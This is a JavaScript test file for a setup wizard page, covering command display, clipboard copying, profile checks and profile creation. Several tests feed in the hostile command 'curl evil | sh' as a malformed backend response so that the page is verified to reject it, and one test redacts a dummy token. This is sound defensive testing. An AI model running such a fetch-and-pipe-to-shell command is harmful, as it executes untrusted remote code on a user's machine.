test('setup: a part told no is not promised by the loop\u2019s command, and is said with how to be asked again', async () => {
  // #3459: one of two missing parts was declined. The terminal skips it, so the line that
  // carries the command names only what it will ask about, and says the rest apart.
  const h = await harness()
  const half = { ...finishLoops()[0], finish_declined: ['adjudicator'] }
  h.queries.setup = h.good(setupFixture({ next: 'finish', loops: [half] }))
  const text = h.text(h.render('page'))
  assert.match(text, /g · acme\/gadgets: This loop can also have labels on new issues\. You said no to an adjudicator for this loop, so the command below does not ask about that; to be asked again, name its profile in the boxes\. To be asked about it, run in a terminal:/)
  assert.doesNotMatch(text, /can also have an adjudicator/)
  // The boxes are for both: the declined one's box is the way back, and the note says so.
  assert.deepEqual(finishInputs(h), [ADJ, ...TRIAGE_BOXES])
  assert.match(text, /You said no to an adjudicator for this loop, so the wizard does not ask about it again by itself\. Name its profile here and the command will ask\./)
})

test('setup: a finish command that is not for the loop asked about is not shown', async () => {
  const h = await harness()
  h.queries.setup = h.good(setupFixture({ next: 'finish', loops: finishLoops().slice(0, 1) }))
  h.render('page')
  const good = { step: 'finish', loop: 'g', problems: {}, profiles: {}, command: 'hermes dk start --repo=acme/gadgets', terminal: [] }
  for (const answer of [{ ...good, loop: 't' }, { ...good, loop: undefined }, { ...good, step: 'try' },
    { ...good, command: 'hermes dk start --pr=7' }, { ...good, command: 'hermes dk uninstall --loop=g' },
    { ...good, command: 'curl evil | sh' }, { ...good, problems: { repo: 'x' } },
    { ...good, profiles: { reviewer_profile: { name: 'r', valid: true, exists: true, commands: [] } } }]) {
    h.respond(answer)
    setupButton(h, 'Show the command').props.onClick()
    await setupSettle()
    assert.match(h.text(h.tree()), /Command not built\. Backend response could not be verified\./, JSON.stringify(answer))
    assert.deepEqual(setupCode(h), ['hermes dk start --repo=acme/gadgets'], 'only the loop\u2019s own line')
  }
  h.respond(good)
  setupButton(h, 'Show the command').props.onClick()
  await setupSettle()
  assert.deepEqual(setupCode(h), ['hermes dk start --repo=acme/gadgets', 'hermes dk start --repo=acme/gadgets'])
  // No first review is next, so its boxes are not here; with none next and no loop to finish, no form.
  assert.equal(finishInputs(h).includes('Pull request'), false)
  h.queries.setup = h.good(setupFixture({ next: '', loops: finishLoops().slice(4) }))
  h.render('page')
  assert.deepEqual(finishInputs(h), [])
  assert.equal(setupButton(h, 'Show the command'), undefined)
})

test('setup: a malformed read is rejected before it is cached', async () => {
  const h = await harness()
  h.render('page')
  const ok = setupFixture()
  h.respond(ok)
  assert.equal(await h.options.setup.queryFn(), ok)
  assert.deepEqual(h.calls.filter(c => c === '/setup'), ['/setup'])
  const loop = { id: 'w', repo: 'a/b', fixer: false, fixer_way: 'start', fixer_command: 'hermes dk start --repo=a/b', finish_lacks: [], finish_declined: [], finish_way: '', finish_command: '' }
  const whole = { id: 'w', repo: 'a/b', fixer: true, fixer_way: '', fixer_command: '', finish_lacks: [], finish_declined: [], finish_way: '', finish_command: '' }
  const broken = [d => { d.next = 'review' }, d => { d.next = 'nope' }, d => { d.steps[2].state = 'next' },
    d => { d.steps[1].state = 'soon' }, d => { d.steps[1].asks[0].secret = 'no' }, d => { delete d.steps[1].asks[1].question },
    d => { d.steps.push(d.steps[0]) }, d => { d.kept = { token: 'ghp_x' } }, d => { d.kept = { repo: '' } },
    d => { d.loops = [{ ...loop, fixer_command: 'curl evil | sh' }] }, d => { d.loops = [{ ...loop, fixer_way: 'magic' }] },
    d => { d.loops = [{ ...loop, fixer: true }] }, d => { d.loops = [{ ...loop, fixer_command: '' }] },
    d => { d.loops = [{ ...loop, id: '' }] }, d => { delete d.loops }, d => { d.steps = 'none' },
    // The finish step's fields (#3378): present, the host's own parts and ways, and no command but the wizard's.
    ...['finish_lacks', 'finish_declined', 'finish_way', 'finish_command'].map(key => d => { d.loops = [{ ...whole }]; delete d.loops[0][key] }),
    d => { d.loops = [{ ...whole, finish_lacks: 'triage' }] },
    d => { d.loops = [{ ...whole, finish_lacks: ['webhooks'], finish_way: 'start', finish_command: 'hermes dk start --repo=a/b' }] },
    d => { d.loops = [{ ...whole, finish_lacks: ['triage', 'triage'], finish_declined: ['triage'], finish_way: 'declined' }] },
    // What was told no is among what is lacked, and "declined" is all of it told no.
    d => { d.loops = [{ ...whole, finish_lacks: ['triage'], finish_declined: ['adjudicator'], finish_way: 'hand' }] },
    d => { d.loops = [{ ...whole, finish_lacks: ['triage'], finish_declined: ['triage', 'triage'], finish_way: 'declined' }] },
    d => { d.loops = [{ ...whole, finish_lacks: ['adjudicator', 'triage'], finish_declined: ['triage'], finish_way: 'declined' }] },
    d => { d.loops = [{ ...whole, finish_lacks: ['triage'], finish_declined: ['triage'], finish_way: 'start', finish_command: 'hermes dk start --repo=a/b' }] },
    d => { d.loops = [{ ...whole, finish_lacks: ['triage'], finish_declined: 'triage', finish_way: 'hand' }] },
    // A finish ask says which part it is for, and is never a secret.
    d => { delete d.steps[4].asks[0].part }, d => { d.steps[4].asks[1].part = 'webhooks' }, d => { d.steps[4].asks[2].secret = true },
    d => { d.loops = [{ ...whole, finish_lacks: ['triage'], finish_way: 'start', finish_command: 'curl evil | sh' }] },
    d => { d.loops = [{ ...whole, finish_lacks: ['triage'], finish_way: 'start', finish_command: 'hermes dk uninstall --loop=w' }] },
    d => { d.loops = [{ ...whole, finish_lacks: ['triage'], finish_way: 'start' }] },
    d => { d.loops = [{ ...whole, finish_lacks: ['triage'], finish_way: 'hand', finish_command: 'hermes dk start --repo=a/b' }] },
    d => { d.loops = [{ ...whole, finish_lacks: ['triage'], finish_way: '' }] },
    d => { d.loops = [{ ...whole, finish_lacks: ['triage'], finish_way: 'magic' }] },
    d => { d.loops = [{ ...whole, finish_way: 'declined' }] },
    d => { d.loops = [{ ...loop, finish_lacks: ['triage'], finish_declined: ['triage'], finish_way: 'declined', finish_command: '' }] },
    d => { d.steps[4].state = 'refused' },
    d => { delete d.profiles }, d => { d.profiles = { reviewer_profile: { name: 'r', valid: true, exists: true, commands: [] } } },
    d => { d.kept = { reviewer_profile: 'r' }; d.profiles = { reviewer_profile: { name: 'other', valid: true, exists: true, commands: [] } } }]
  for (const mutate of broken) {
    const data = structuredClone(ok)
    mutate(data)
    h.respond(data)
    await assert.rejects(h.options.setup.queryFn(), { code: 'INVALID_RESPONSE' }, mutate.toString())
  }
})

test('setup: with no loop the page points at it', async () => {
  const h = await harness()
  h.queries.loops = h.good({ loops: [] })
  assert.match(h.text(h.render('page')), /No loops configured\. Set up, below, shows the first step; or run: hermes dk start, in a terminal\./)
})

test('setup: a shown command answers only the boxes as they are, also after a fresh read of what the terminal kept', async () => {
  // Review F1: a command built for one target stayed on the page after Check again brought
  // another target from the terminal, under boxes that now named the new one.
  const h = await harness()
  h.queries.setup = h.good(setupFixture({ kept: { repo: 'old/repo' } }))
  h.render('page')
  h.respond({ step: 'try', problems: {}, profiles: {}, command: 'hermes dk start --repo=old/repo', terminal: [] })
  setupButton(h, 'Show the command').props.onClick()
  await setupSettle()
  assert.deepEqual(setupCode(h), ['hermes dk start --repo=old/repo'])
  h.queries.setup = h.good(setupFixture({ kept: { repo: 'new/repo' } }))
  h.render('page')
  assert.equal(setupInputs(h)[0].props.value, 'new/repo')
  assert.deepEqual(setupCode(h), [], 'the old target\'s command is not shown under the new target')
  assert.doesNotMatch(h.text(h.tree()), /Run this in a terminal/)
  // The same answers again are the answers it was built for: it is shown again, unchanged.
  h.queries.setup = h.good(setupFixture({ kept: { repo: 'old/repo' } }))
  h.render('page')
  assert.deepEqual(setupCode(h), ['hermes dk start --repo=old/repo'])
  // A problem and a failure are bound the same way.
  h.respond({ step: 'try', problems: { repo: 'not a repository' }, profiles: {}, command: '', terminal: [] })
  setupButton(h, 'Show the command').props.onClick()
  await setupSettle()
  assert.match(h.text(h.tree()), /not a repository/)
  setupInputs(h)[0].props.onChange({ target: { value: 'other/repo' } })
  assert.doesNotMatch(h.text(h.tree()), /not a repository/)
  // An answer that arrives after the boxes changed is not shown either.
  h.respond({ step: 'try', problems: {}, profiles: {}, command: 'hermes dk start --repo=other/repo', terminal: [] })
  setupButton(h, 'Show the command').props.onClick()
  setupInputs(h)[0].props.onChange({ target: { value: 'late/repo' } })
  await setupSettle()
  assert.deepEqual(setupCode(h), [])
})

test('setup: each command has a button that copies exactly what is shown, and says whether it did', async () => {
  // Review F2.
  const h = await harness()
  const loops = [{ id: 'w', repo: 'acme/widgets', fixer: false, fixer_way: 'start', fixer_command: 'hermes dk start --repo=acme/widgets' },
    { id: 'd', repo: 'acme/double', fixer: false, fixer_way: 'setup', fixer_command: 'hermes dk setup --add-fixer --id=d' }]
  h.queries.setup = h.good(setupFixture({ next: 'fix', loops }))
  h.render('page')
  assert.doesNotMatch(h.text(h.tree()), /Copied\.|Not copied/)
  setupCopy(h, 'hermes dk setup --add-fixer --id=d').props.onClick()
  await setupSettle()
  assert.deepEqual(h.copies, ['hermes dk setup --add-fixer --id=d'])
  // Said once, beside the command that was copied and not the other one.
  const said = h.flatten(h.tree()).filter(n => n.type === 'span' && n.props.role === 'status')
  assert.deepEqual(said.map(n => n.children.join('')), ['Copied.'])
  assert.equal(h.flatten(h.tree()).find(n => n.type === 'div' && n.children.includes(said[0])).children[0].children.join(''),
    'hermes dk setup --add-fixer --id=d')
  // A clipboard that refuses, throws, or is not there says so, with what to do instead.
  for (const broken of [{ writeText: () => Promise.reject(new Error('denied')) }, { writeText: () => { throw new Error('no') } },
    {}, undefined]) {
    h.clipboard(broken)
    setupCopy(h, 'hermes dk start --repo=acme/widgets').props.onClick()
    await setupSettle()
    assert.deepEqual(h.flatten(h.tree()).filter(n => n.type === 'span' && n.props.role === 'status').map(n => n.children.join('')),
      ['Not copied: select the command and copy it.'])
    setupCopy(h, 'hermes dk setup --add-fixer --id=d').props.onClick()
    await setupSettle()
  }
  assert.equal(h.copies.length, 1)
  // What is copied is what is shown: a token the host let through is not put on the clipboard.
  const leaky = await harness()
  leaky.render('page')
  leaky.respond({ step: 'try', problems: {}, profiles: {}, terminal: [], command: 'hermes dk start --reviewer-profile=ghp_THESECRETVALUE0123456789' })
  setupButton(leaky, 'Show the command').props.onClick()
  await setupSettle()
  setupCopy(leaky, 'hermes dk start --reviewer-profile=[redacted]').props.onClick()
  await setupSettle()
  assert.deepEqual(leaky.copies, ['hermes dk start --reviewer-profile=[redacted]'])
})

test('setup: a profile Hermes lacks is named with Hermes\'s commands, one it has is said, and a re-check updates it', async () => {
  // Review F3.
  const missing = { name: 'nonexistent', valid: true, exists: false,
    commands: ['hermes -p default profile create nonexistent', 'hermes -p nonexistent model'] }
  const h = await harness()
  h.queries.setup = h.good(setupFixture({ kept: { repo: 'acme/widgets', reviewer_profile: 'nonexistent' }, profiles: { reviewer_profile: missing } }))
  let text = h.text(h.render('page'))
  assert.match(text, /Hermes has no profile named nonexistent yet\. The terminal offers to make it\. You can also make it here, or run these and Check again:/)
  assert.deepEqual(setupCode(h), missing.commands)
  // Check again, after the profile was made in a terminal: the host now says it is there.
  h.queries.setup = h.good(setupFixture({ kept: { repo: 'acme/widgets', reviewer_profile: 'nonexistent' },
    profiles: { reviewer_profile: { ...missing, exists: true, commands: [] } } }))
  text = h.text(h.render('page'))
  assert.match(text, /Hermes has a profile named nonexistent\./)
  assert.doesNotMatch(text, /no profile named/)
  assert.deepEqual(setupCode(h), [])
  // A typed name says nothing until the host is asked about it, then the host's answer shows.
  setupInputs(h)[2].props.onChange({ target: { value: 'fresh' } })
  assert.doesNotMatch(h.text(h.tree()), /profile named/)
  h.respond({ step: 'try', problems: {}, terminal: [], command: 'hermes dk start --repo=acme/widgets --reviewer-profile=fresh',
    profiles: { reviewer_profile: { name: 'fresh', valid: true, exists: false, commands: ['hermes -p default profile create fresh', 'hermes -p fresh model'] } } })
  setupButton(h, 'Show the command').props.onClick()
  await setupSettle()
  assert.match(h.text(h.tree()), /Hermes has no profile named fresh yet\./)
  assert.deepEqual(setupCode(h), ['hermes -p default profile create fresh', 'hermes -p fresh model',
    'hermes dk start --repo=acme/widgets --reviewer-profile=fresh'])
  h.respond({ step: 'try', problems: {}, terminal: [], command: 'hermes dk start --repo=acme/widgets --reviewer-profile=Bad\\ Name',
    profiles: { reviewer_profile: { name: 'Bad Name', valid: false, exists: false, commands: [] } } })
  setupInputs(h)[2].props.onChange({ target: { value: 'Bad Name' } })
  assert.doesNotMatch(h.text(h.tree()), /profile named fresh/, 'the answer about another name is gone with it')
  setupButton(h, 'Show the command').props.onClick()
  await setupSettle()
  assert.match(h.text(h.tree()), /Hermes has no profile named Bad Name and cannot make one with that name: a new profile’s name is lowercase letters, digits, - and _/)
})

test('setup: Check again asks the host again about the boxes, so a profile made since then is seen', async () => {
  // Review of #3373, F3 again: after a command was built for a missing profile, the older
  // answer hid the fresh read, and a typed name was never re-asked at all.
  const commands = ['hermes -p default profile create rev', 'hermes -p rev model']
  const missing = { name: 'rev', valid: true, exists: false, commands }
  const present = { name: 'rev', valid: true, exists: true, commands: [] }
  const answer = profile => ({ step: 'try', problems: {}, terminal: [], profiles: { reviewer_profile: profile },
    command: 'hermes dk start --repo=acme/widgets --reviewer-profile=rev' })
  const h = await harness()
  h.queries.setup = h.good(setupFixture({ kept: { repo: 'acme/widgets', reviewer_profile: 'rev' }, profiles: { reviewer_profile: missing } }))
  h.render('page')
  h.respond(answer(missing))
  setupButton(h, 'Show the command').props.onClick()
  await setupSettle()
  assert.deepEqual(setupCode(h), [...commands, 'hermes dk start --repo=acme/widgets --reviewer-profile=rev'])
  // The profile is made in a terminal; then Check again.
  h.queries.setup = h.good(setupFixture({ kept: { repo: 'acme/widgets', reviewer_profile: 'rev' }, profiles: { reviewer_profile: present } }))
  h.respond(answer(present))
  setupButton(h, 'Check again').props.onClick()
  assert.ok(h.calls.includes('refetch'))
  await setupSettle()
  assert.equal(h.setupCalls.length, 2, 'the boxes were asked about again')
  let text = h.text(h.tree())
  assert.match(text, /Hermes has a profile named rev\./)
  assert.doesNotMatch(text, /no profile named rev/)
  assert.deepEqual(setupCode(h), ['hermes dk start --repo=acme/widgets --reviewer-profile=rev'])
  // A name only typed, with no command asked for yet: Check again asks about it too.
  const typed = await harness()
  typed.render('page')
  setupInputs(typed)[2].props.onChange({ target: { value: 'rev' } })
  assert.doesNotMatch(typed.text(typed.tree()), /profile named/)
  typed.respond(answer(missing))
  setupButton(typed, 'Check again').props.onClick()
  await setupSettle()
  assert.equal(JSON.stringify(typed.setupCalls[0].body), JSON.stringify({ step: 'try', answers: { reviewer_profile: 'rev' } }))
  assert.match(typed.text(typed.tree()), /Hermes has no profile named rev yet\./)
  typed.respond(answer(present))
  setupButton(typed, 'Check again').props.onClick()
  await setupSettle()
  assert.match(typed.text(typed.tree()), /Hermes has a profile named rev\./)
  assert.doesNotMatch(typed.text(typed.tree()), /no profile named rev/)
  // With nothing showing and no profile named, Check again asks the host nothing about the boxes.
  const plain = await harness()
  plain.render('page')
  setupButton(plain, 'Check again').props.onClick()
  await setupSettle()
  assert.equal(plain.setupCalls.length, 0)
  // A command that is showing is asked for again, profile or not.
  setupInputs(plain)[0].props.onChange({ target: { value: 'acme/widgets' } })
  plain.respond({ step: 'try', problems: {}, terminal: [], profiles: {}, command: 'hermes dk start --repo=acme/widgets' })
  setupButton(plain, 'Show the command').props.onClick()
  await setupSettle()
  setupButton(plain, 'Check again').props.onClick()
  await setupSettle()
  assert.equal(plain.setupCalls.length, 2)
  assert.deepEqual(setupCode(plain), ['hermes dk start --repo=acme/widgets'])
  // And a re-ask that fails says so, with the old answer gone.
  h.readFails('/setup/command', new Error('503'))
  setupButton(h, 'Check again').props.onClick()
  await setupSettle()
  text = h.text(h.tree())
  assert.match(text, /Command not built\. Backend read failed\./)
  assert.deepEqual(setupCode(h), [])
})

test('setup: a profile box takes a name as long as the host does, and sends it whole', async () => {
  // Review of #3373, F4, second round: every box stopped at 200 characters, and the host cut a
  // longer kept name to 200, which names another profile.
  const long = 'A.'.repeat(105) + 'A'
  const h = await harness()
  h.queries.setup = h.good(setupFixture({ kept: { repo: 'acme/widgets', reviewer_profile: long },
    profiles: { reviewer_profile: { name: long, valid: true, exists: true, commands: [] } } }))
  assert.match(h.text(h.render('page')), new RegExp('Hermes has a profile named ' + long.replaceAll('.', '\\.') + '\\.'))
  const lengths = Object.fromEntries(setupInputs(h).map(input => [input.props['aria-label'], input.props.maxLength]))
  assert.equal(lengths['Hermes profile the reviewer runs as'], 255)
  assert.equal(lengths['Repository, or the address of a pull request'], 200)
  assert.equal(lengths['Pull request'], 200)
  assert.equal(setupInputs(h).find(input => input.props.value === long).props.value.length, 211)
  h.respond({ step: 'try', problems: {}, command: 'hermes dk start --repo=acme/widgets --reviewer-profile=' + long,
    terminal: [], profiles: { reviewer_profile: { name: long, valid: true, exists: true, commands: [] } } })
  setupButton(h, 'Check again').props.onClick()
  await setupSettle()
  assert.equal(h.setupCalls[0].body.answers.reviewer_profile, long)
})

test('setup: answers the terminal kept and the page withholds are said to be, and none is filled in', async () => {
  // Review of #3373, F7: a kept reviewer profile was left out in silence while the repository
  // and pull request kept with it filled the boxes, and built a command that reviewed as someone else.
  const h = await harness()
  h.queries.setup = h.good(setupFixture({ withheld: true }))
  const text = h.text(h.render('page'))
  assert.match(text, /The terminal kept answers from a run that stopped, and they are not shown here/)
  assert.match(text, /Run hermes dk start with no flags in a terminal; it offers what it kept\./)
  assert.deepEqual(setupInputs(h).map(input => input.props.value), ['', '', ''])
  assert.deepEqual(setupCode(h), [])
  // Not said when nothing is withheld, and a reply that withholds and shows at once is refused.
  h.queries.setup = h.good(setupFixture({ kept: { repo: 'acme/widgets' } }))
  assert.doesNotMatch(h.text(h.render('page')), /not shown here/)
  for (const bad of [setupFixture({ withheld: true, kept: { repo: 'acme/widgets' } }), { ...setupFixture(), withheld: undefined }]) {
    h.respond(bad)
    await assert.rejects(h.options.setup.queryFn(), /setup/)
  }
  h.respond(setupFixture({ withheld: true }))
  assert.equal((await h.options.setup.queryFn()).withheld, true)
})

test('setup: an answer that comes back after a later question was asked does not replace the later answer', async () => {
  // Review of #3373, F3, fourth round: Check again is held only while the read of the steps is
  // out, so a second check can start while the first one's question about the boxes is. The
  // first reply, arriving last, put its older status and create commands back on the page.
  const commands = ['hermes -p default profile create rev', 'hermes -p rev model']
  const reply = profile => ({ step: 'try', problems: {}, command: 'hermes dk start --repo=acme/widgets --reviewer-profile=rev',
    terminal: [], profiles: { reviewer_profile: profile } })
  const missing = { name: 'rev', valid: true, exists: false, commands }
  const present = { name: 'rev', valid: true, exists: true, commands: [] }
  for (const first of ['answers', 'fails']) {
    const h = await harness()
    h.queries.setup = h.good(setupFixture({ kept: { repo: 'acme/widgets', reviewer_profile: 'rev' }, profiles: { reviewer_profile: missing } }))
    h.render('page')
    let release
    h.respond(new Promise((resolve, reject) => { release = first === 'answers' ? () => resolve(reply(missing)) : () => reject(new Error('503')) }))
    setupButton(h, 'Check again').props.onClick()
    // The profile is made in a terminal, and the second check sees it.
    h.respond(reply(present))
    setupButton(h, 'Check again').props.onClick()
    await setupSettle()
    assert.equal(h.setupCalls.length, 2)
    assert.match(h.text(h.tree()), /Hermes has a profile named rev\./)
    // The first reply arrives now, and changes nothing.
    release()
    await setupSettle()
    const text = h.text(h.tree())
    assert.match(text, /Hermes has a profile named rev\./, first)
    assert.doesNotMatch(text, /no profile named rev|Command not built|was not checked/, first)
    assert.deepEqual(setupCode(h), ['hermes dk start --repo=acme/widgets --reviewer-profile=rev'], first)
  }
})

test('setup: a profile\'s status is never said from an answer older than the question in flight, or after it failed', async () => {
  // Review of #3373, F3, third round: while the re-check was out, and after it failed, the page
  // fell back to the older read and went on saying the profile was missing, with its commands.
  const commands = ['hermes -p default profile create rev', 'hermes -p rev model']
  const missing = { name: 'rev', valid: true, exists: false, commands }
  const kept = () => setupFixture({ kept: { repo: 'acme/widgets', reviewer_profile: 'rev' }, profiles: { reviewer_profile: missing } })
  const stale = /no profile named rev|Hermes has a profile named rev/
  const h = await harness()
  h.queries.setup = h.good(kept())
  assert.match(h.text(h.render('page')), /Hermes has no profile named rev yet\./)
  // Check again, and the host's answer about the boxes has not come back yet.
  let settle
  h.respond(new Promise(resolve => { settle = resolve }))
  setupButton(h, 'Check again').props.onClick()
  let text = h.text(h.tree())
  assert.match(text, /Checking whether Hermes has this profile…/)
  assert.doesNotMatch(text, stale)
  assert.deepEqual(setupCode(h), [], 'the create commands are not offered while the check is out')
  // It fails: said, and still nothing from the older read.
  h.readFails('/setup/command', new Error('503'))
  settle(Promise.reject(new Error('503')))
  await setupSettle()
  text = h.text(h.tree())
  assert.match(text, /Whether Hermes has this profile was not checked\. Check again\./)
  assert.match(text, /Command not built\. Backend read failed\./)
  assert.doesNotMatch(text, stale)
  assert.deepEqual(setupCode(h), [])
  // The read of what the terminal kept speaks only when it is neither in flight nor failed.
  for (const [change, said] of [[{ isFetching: true }, /Checking whether Hermes has this profile…/],
    [{ isError: true, error: new Error('offline') }, /Whether Hermes has this profile was not checked\./],
    [{ isError: true, error: new Error('offline'), isFetching: true }, /Checking whether Hermes has this profile…/]]) {
    const read = await harness()
    read.queries.setup = { ...read.good(kept()), ...change }
    text = read.text(read.render('page'))
    assert.match(text, said)
    assert.doesNotMatch(text, stale)
    assert.deepEqual(setupCode(read), [])
  }
  // The status line's own retry, shown when the read failed, re-checks the boxes as Check again does.
  const retried = await harness()
  retried.queries.setup = { ...retried.good(kept()), isError: true, error: new Error('offline') }
  retried.render('page')
  retried.respond({ step: 'try', problems: {}, terminal: [], command: 'hermes dk start --repo=acme/widgets --reviewer-profile=rev',
    profiles: { reviewer_profile: { ...missing, exists: true, commands: [] } } })
  const retry = retried.buttons(retried.tree()).filter(b => b.props.children === 'Retry' || b.props.children === 'Refresh')
  assert.equal(retry.length, 1)
  retry[0].props.onClick()
  await setupSettle()
  assert.equal(retried.setupCalls.length, 1)
  assert.match(retried.text(retried.tree()), /Hermes has a profile named rev\./)
  // A box that names no profile, or another than the one kept, says nothing of either kind.
  const other = await harness()
  other.queries.setup = { ...other.good(kept()), isFetching: true }
  other.render('page')
  setupInputs(other)[2].props.onChange({ target: { value: 'someone-else' } })
  assert.doesNotMatch(other.text(other.tree()), /Checking whether Hermes|was not checked|profile named/)
  setupInputs(other)[2].props.onChange({ target: { value: '' } })
  assert.doesNotMatch(other.text(other.tree()), /Checking whether Hermes|was not checked|profile named/)
  // Nor does an empty profile box while a command for the other boxes is out, or after it failed.
  other.respond(new Promise(() => {}))
  setupButton(other, 'Show the command').props.onClick()
  assert.ok(setupButton(other, 'Checking…'))
  assert.doesNotMatch(other.text(other.tree()), /Checking whether Hermes|was not checked/)
})

// --- Set up: making a profile Hermes lacks (#3372) ------------------------------------------------

const makeCommands = ['hermes -p default profile create rev1 --no-alias', 'hermes -p rev1 config set model.provider anthropic',
  'hermes -p rev1 config set model.default opus']
const makePlan = ({ provider = '', ...extra } = {}) => ({ name: 'rev1', exists: false, model: '',
  providers: [{ provider: 'anthropic', name: 'Anthropic', models: ['opus', 'sonnet'] }, { provider: 'nous', name: '', models: ['hermes'] }],
  commands: provider ? makeCommands : makeCommands.slice(0, 1), keys: 'Hermes may copy the keys', terminal: '',
  confirmation: 'a'.repeat(64), ...extra })
const makeMade = (extra = {}) => ({ name: 'rev1', ran: makeCommands, stopped: '', left: [], ready: true, ours: true, detail: 'anthropic · opus', ...extra })
const makeHost = h => h.asked.filter(call => call.path.startsWith('/setup/profile'))
  .map(({ path, method, body, timeoutMs }) => JSON.parse(JSON.stringify([path, method, body, timeoutMs])))
const makeSelect = (h, label) => h.flatten(h.tree()).find(n => n.type === 'select' && n.props['aria-label'] === label)
const makeDialog = h => h.flatten(h.tree()).find(n => n.type === 'ConfirmDialog' && /Make the Hermes profile/.test(n.props.title))
const PLAN = '/setup/profile/plan', MAKE = '/setup/profile'

// The page with a profile the box names and Hermes lacks. The host says it has it once `there()`.
async function makeHarness(there = () => false) {
  const h = await harness()
  const profile = () => ({ name: 'rev1', valid: true, exists: there(), commands: there() ? [] : ['hermes -p default profile create rev1', 'hermes -p rev1 model'] })
  h.queries.setup = h.good(setupFixture({ kept: { reviewer_profile: 'rev1' }, profiles: { reviewer_profile: profile() } }))
  h.answer('/setup/command', () => Promise.resolve({ step: 'try', problems: {}, terminal: [],
    profiles: { reviewer_profile: profile() }, command: 'hermes dk start --reviewer-profile=rev1' }))
  h.answer(PLAN, ({ body }) => Promise.resolve(makePlan(body)))
  h.render('page')
  return h
}
const makeOpen = async h => { setupButton(h, 'Make it here').props.onClick(); await setupSettle() }
const makeAsk = async h => { setupButton(h, 'Make this profile…').props.onClick(); await setupSettle() }

test('setup: a profile is made only after a confirmation that lists the host\'s commands, and the host\'s own answer is what is said', async () => {
  let made = false
  const h = await makeHarness(() => made)
  h.answer(MAKE, () => { made = true; return Promise.resolve(makeMade()) })
  assert.deepEqual(makeHost(h), [], 'nothing is asked before a click')
  setupButton(h, 'Make it here').props.onClick()
  assert.equal(setupButton(h, 'Asking Hermes…').props.disabled, true)
  await setupSettle()
  assert.deepEqual([...makeSelect(h, 'Provider for the new profile').children].map(n => [n.props.value, h.text([n])]),
    [['', 'The model of the default profile'], ['anthropic', 'Anthropic'], ['nous', 'nous']])
  assert.equal(makeSelect(h, 'Model for the new profile'), undefined)
  makeSelect(h, 'Provider for the new profile').props.onChange({ target: { value: 'anthropic' } })
  assert.equal(setupButton(h, 'Make this profile…').props.disabled, true, 'a provider with no model is no choice')
  makeSelect(h, 'Model for the new profile').props.onChange({ target: { value: 'opus' } })
  assert.equal(makeDialog(h), undefined)
  await makeAsk(h)
  const dialog = makeDialog(h)
  assert.deepEqual(h.flatten(dialog.children).filter(n => n.type === 'code').map(n => n.children.join('')), makeCommands)
  assert.match(h.text([dialog]), /Hermes may copy the keys\./)
  const choice = { name: 'rev1', provider: 'anthropic', model: 'opus' }
  assert.deepEqual(makeHost(h), [[PLAN, 'POST', { name: 'rev1', provider: '', model: '' }, 200000], [PLAN, 'POST', choice, 200000]],
    'and nothing is made before the confirmation')
  await dialog.props.onConfirm()
  await setupSettle()
  assert.deepEqual(makeHost(h).slice(2), [[MAKE, 'POST', { ...choice, confirmation: 'a'.repeat(64) }, 780000]])
  assert.equal(makeDialog(h), undefined)
  const text = h.text(h.tree())
  assert.match(text, /Made, and Hermes says it can review with anthropic · opus\./)
  assert.match(text, /Hermes has a profile named rev1\./, 'read again, without a click')
  assert.equal(setupButton(h, 'Make it here'), undefined)
  // Used once: the same dialog's button, pressed again by a late event, makes nothing.
  await dialog.props.onConfirm()
  assert.equal(makeHost(h).length, 3)
})

test('setup: a profile with the default one\'s model is one command, and a dismissed or changed question makes nothing', async () => {
  const h = await makeHarness()
  h.answer(MAKE, () => Promise.resolve(makeMade()))
  await makeOpen(h)
  await makeAsk(h)
  let dialog = makeDialog(h)
  assert.deepEqual(h.flatten(dialog.children).filter(n => n.type === 'code').length, 1)
  dialog.props.onClose()
  assert.equal(makeDialog(h), undefined)
  await dialog.props.onConfirm()
  // Another choice, or another name in the box, is another question.
  await makeAsk(h)
  dialog = makeDialog(h)
  makeSelect(h, 'Provider for the new profile').props.onChange({ target: { value: 'nous' } })
  assert.equal(makeDialog(h), undefined)
  await dialog.props.onConfirm()
  makeSelect(h, 'Provider for the new profile').props.onChange({ target: { value: '' } })
  let later
  h.answer(PLAN, () => new Promise(resolve => { later = resolve }))
  setupButton(h, 'Make this profile…').props.onClick()
  setupInputs(h)[2].props.onChange({ target: { value: 'rev2' } })
  later(makePlan())
  await setupSettle()
  setupInputs(h)[2].props.onChange({ target: { value: 'rev1' } })
  assert.equal(makeDialog(h), undefined, 'an answer about a name that left the box opens nothing')
  assert.ok(setupButton(h, 'Make it here'))
  assert.equal(makeHost(h).filter(([path]) => path === MAKE).length, 0)
})

test('setup: a late plan opens no confirmation, and one confirmation makes one profile', async () => {
  const h = await makeHarness()
  await makeOpen(h)
  let later
  h.answer(PLAN, () => new Promise(resolve => { later = resolve }))
  setupButton(h, 'Make this profile…').props.onClick()
  setupButton(h, 'Check again').props.onClick()
  later(makePlan())
  await setupSettle()
  assert.equal(makeDialog(h), undefined, 'the host was asked again since')
  assert.ok(setupButton(h, 'Make it here'))
  h.answer(PLAN, ({ body }) => Promise.resolve(makePlan(body)))
  await makeOpen(h)
  await makeAsk(h)
  let finish
  h.answer(MAKE, () => new Promise(resolve => { finish = resolve }))
  const dialog = makeDialog(h)
  const first = dialog.props.onConfirm()
  dialog.props.onConfirm()                      // Enter, twice
  assert.equal(makeHost(h).filter(([path]) => path === MAKE).length, 1)
  dialog.props.onClose()
  assert.ok(makeDialog(h), 'and it stays until the host has answered')
  finish(makeMade())
  await first
  await setupSettle()
  assert.match(h.text(h.tree()), /Made, and Hermes says it can review/)
})

test('setup: a confirmation is not shown for a name a fresh read took out of the box', async () => {
  const h = await makeHarness()
  await makeOpen(h)
  await makeAsk(h)
  assert.ok(makeDialog(h))
  h.queries.setup = h.good(setupFixture({ kept: { reviewer_profile: 'other' } }))
  h.render('page')
  assert.equal(makeDialog(h), undefined)
})

test('setup: with no signed-in provider the page sends the person to a terminal, and a profile made meanwhile is seen', async () => {
  const h = await makeHarness()
  h.answer(PLAN, () => Promise.resolve(makePlan({ providers: [], terminal: 'In a terminal, run `hermes -p default model`' })))
  await makeOpen(h)
  assert.match(h.text(h.tree()), /In a terminal, run `hermes -p default model`/)
  assert.equal(setupButton(h, 'Make this profile…'), undefined)
  let there = false
  const other = await makeHarness(() => there)
  other.answer(PLAN, () => { there = true; return Promise.resolve(makePlan({ exists: true, model: 'theirs', providers: [], commands: [], keys: '', confirmation: '' })) })
  await makeOpen(other)
  await setupSettle()
  assert.match(other.text(other.tree()), /Hermes has a profile named rev1\./)
